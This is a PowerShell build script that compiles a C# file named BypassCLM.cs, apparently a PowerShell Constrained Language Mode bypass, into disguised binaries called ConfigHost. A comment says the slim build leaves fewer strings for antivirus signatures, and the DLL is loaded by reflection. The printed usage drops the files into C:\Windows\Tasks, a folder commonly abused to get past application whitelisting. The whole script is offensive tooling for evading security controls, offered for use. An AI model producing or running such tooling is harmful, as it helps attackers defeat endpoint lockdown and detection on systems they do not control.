$ErrorActionPreference = 'Stop'

$csc = Join-Path $env:windir 'Microsoft.NET\Framework64\v4.0.30319\csc.exe'
if (-not (Test-Path $csc)) { throw "csc.exe not found at $csc" }

$sma = Get-ChildItem "$env:windir\Microsoft.Net\assembly\GAC_MSIL\System.Management.Automation" -Filter '*.dll' -Recurse |
       Select-Object -First 1 -ExpandProperty FullName
if (-not $sma) { throw 'System.Management.Automation.dll not found in GAC' }

$src = Join-Path $PSScriptRoot 'BypassCLM.cs'
if (-not (Test-Path $src)) { throw "Source not found: $src" }

$ref = "/reference:`"$sma`""

Write-Host "csc: $csc" -Fore Cyan
Write-Host "SMA: $sma" -Fore Cyan

# Full EXE: WinPS 5.1 runspace, core modules pre-loaded, all cmdlets work.
& $csc /nologo /target:exe /define:FULL /platform:x64 /optimize $ref /out:ConfigHost.exe $src
if ($LASTEXITCODE -eq 0) { Write-Host 'ConfigHost.exe      (full)' -Fore Green }

# Slim EXE: minimal runspace, smaller footprint, fewer strings to signature.
& $csc /nologo /target:exe /platform:x64 /optimize $ref /out:ConfigHost-slim.exe $src
if ($LASTEXITCODE -eq 0) { Write-Host 'ConfigHost-slim.exe (slim)' -Fore Green }

# DLL: load via reflection or Add-Type.
#   [Reflection.Assembly]::LoadFrom("ConfigHost.dll"); [ConfigHost.Session]::Run()
& $csc /nologo /target:library /define:FULL,DLL /platform:x64 /optimize $ref /out:ConfigHost.dll $src
if ($LASTEXITCODE -eq 0) { Write-Host 'ConfigHost.dll      (library)' -Fore Green }

Write-Host "`nUsage:" -Fore Yellow
Write-Host '  EXE:  copy ConfigHost.exe C:\Windows\Tasks\; C:\Windows\Tasks\ConfigHost.exe'
Write-Host '  DLL:  [Reflection.Assembly]::LoadFrom("C:\Windows\Tasks\ConfigHost.dll"); [ConfigHost.Session]::Run()'
